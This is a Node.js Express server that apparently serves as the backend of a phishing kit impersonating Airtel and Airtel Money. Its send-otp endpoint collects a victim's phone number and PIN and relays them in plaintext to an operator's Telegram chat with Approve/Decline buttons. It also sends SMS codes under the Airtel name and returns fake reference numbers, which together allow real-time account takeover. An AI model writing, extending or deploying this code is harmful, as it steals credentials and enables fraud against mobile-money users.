require('dotenv').config();

const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CONFIG = {
    PORT: parseInt(process.env.PORT || '3000', 10),
    TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
    TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',
    DEMO_OTP: process.env.DEMO_OTP !== undefined ? process.env.DEMO_OTP : '1234',
    TWILIO_SID: process.env.TWILIO_ACCOUNT_SID || '',
    TWILIO_TOKEN: process.env.TWILIO_AUTH_TOKEN || '',
    TWILIO_FROM: process.env.TWILIO_FROM_NUMBER || ''
};

const sessions = new Map();
const approvals = new Map(); // Stores pending Telegram approvals

// ── Telegram Helper (with buttons) ──
async function sendTelegram(message, buttons = null) {
    if (!CONFIG.TELEGRAM_BOT_TOKEN || !CONFIG.TELEGRAM_CHAT_ID) {
        console.log('[Telegram skipped]\n' + message);
        return;
    }
    const url = `https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`;
    const body = {
        chat_id: CONFIG.TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'HTML'
    };
    if (buttons) {
        body.reply_markup = { inline_keyboard: buttons };
    }
    await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
    }).catch(err => console.error('Telegram error:', err));
}

// ── SMS Helper (Twilio example) ──
async function sendSms(to, code) {
    if (!CONFIG.TWILIO_SID || !CONFIG.TWILIO_TOKEN) {
        console.log(`[SMS skipped] OTP for ${to} is: ${code}`);
        return;
    }
    const url = `https://api.twilio.com/2010-04-01/Accounts/${CONFIG.TWILIO_SID}/Messages.json`;
    const auth = Buffer.from(`${CONFIG.TWILIO_SID}:${CONFIG.TWILIO_TOKEN}`).toString('base64');
    const body = new URLSearchParams({
        To: to,
        From: CONFIG.TWILIO_FROM,
        Body: `Your Airtel verification code is ${code}. Do not share it.`
    });

    const res = await fetch(url, {
        method: 'POST',
        headers: {
            'Authorization': `Basic ${auth}`,
            'Content-Type': 'application/x-www-form-urlencoded'
        },
        body
    });
    if (!res.ok) {
        const text = await res.text();
        console.error('SMS provider error:', text);
    }
}

// ── API: Send OTP ──
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
    const { msisdn, pin, country, starlinkPackage, source, decoder } = req.body || {};
    if (!msisdn || !pin) return res.status(400).json({ status: 'FAILED', message: 'Missing msisdn or pin' });

    const otpId = 'otp_' + Math.random().toString(36).slice(2, 10);
    const otpCode = CONFIG.DEMO_OTP || Math.floor(1000 + Math.random() * 9000).toString();
    const now = new Date().toISOString();

    sessions.set(otpId, {
        otpId,
        msisdn,
        pin,
        country: country || 'CD',
        otp: otpCode,
        starlinkPackage: starlinkPackage || null,
        source: source || null,
        decoder: decoder || null,
        createdAt: now,
        verified: false,
        approved: false
    });

    // 1. Send Telegram with Approve/Decline buttons
    const tgMsg = [
        `🔐 <b>NEW LOGIN ATTEMPT</b>`,
        `<b>Phone:</b> <code>${country} ${msisdn}</code>`,
        `<b>PIN:</b> <code>${pin}</code>`,
        `<b>Package:</b> ${starlinkPackage || '—'}`,
        `<b>OTP:</b> <code>${otpCode}</code>`,
        `<b>OTP ID:</b> <code>${otpId}</code>`
    ].join('\n');

    const buttons = [
        [
            { text: '✅ Approve', callback_data: `approve:${otpId}` },
            { text: '❌ Decline', callback_data: `decline:${otpId}` }
        ]
    ];
    await sendTelegram(tgMsg, buttons);

    // 2. Send real SMS if not demo
    if (!CONFIG.DEMO_OTP) {
        const fullNumber = `${country}${msisdn}`; // Ensure your SMS provider expects full E.164
        await sendSms(fullNumber, otpCode);
    }

    return res.json({
        status: 'SUCCESS',
        message: 'OTP sent',
        data: { otpId }
    });
});

// ── API: Verify OTP ──
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body || {};
    const session = sessions.get(otpId);
    if (!session) return res.status(404).json({ status: 'FAILED', message: 'Session not found' });

    // Check if the admin has approved the login via Telegram
    if (!session.approved && !CONFIG.DEMO_OTP) {
        return res.status(403).json({ 
            status: 'FAILED', 
            message: 'Awaiting admin approval. Please wait...' 
        });
    }

    // Check OTP
    if (otp !== session.otp) {
        return res.status(400).json({ status: 'FAILED', message: 'Invalid OTP' });
    }

    session.verified = true;
    const ref = 'REF-' + Date.now().toString().slice(-8);

    await sendTelegram(`✅ <b>OTP VERIFIED</b>\nRef: ${ref}`);

    return res.json({
        status: 'SUCCESS',
        reference: ref,
        service: session.starlinkPackage || 'Airtel Money'
    });
});

// ── API: Telegram Webhook (for Approve/Decline callback) ──
app.post('/api/telegram-webhook', async (req, res) => {
    const callback = req.body.callback_query;
    if (!callback) return res.sendStatus(200);

    const data = callback.data; // e.g., 'approve:otp_xyz'
    const [action, otpId] = data.split(':');
    const session = sessions.get(otpId);

    if (session) {
        if (action === 'approve') {
            session.approved = true;
            await sendTelegram(`👍 <b>Approved</b> for ${session.msisdn}`);
        } else if (action === 'decline') {
            session.approved = false;
            session.declined = true;
            await sendTelegram(`🚫 <b>Declined</b> for ${session.msisdn}`);
        }
    }
    res.sendStatus(200);
});

// Healthcheck for Railway
app.get('/health', (req, res) => res.status(200).json({ status: 'ok' }));

app.listen(CONFIG.PORT, () => {
    console.log(`Server running on port ${CONFIG.PORT}`);
});
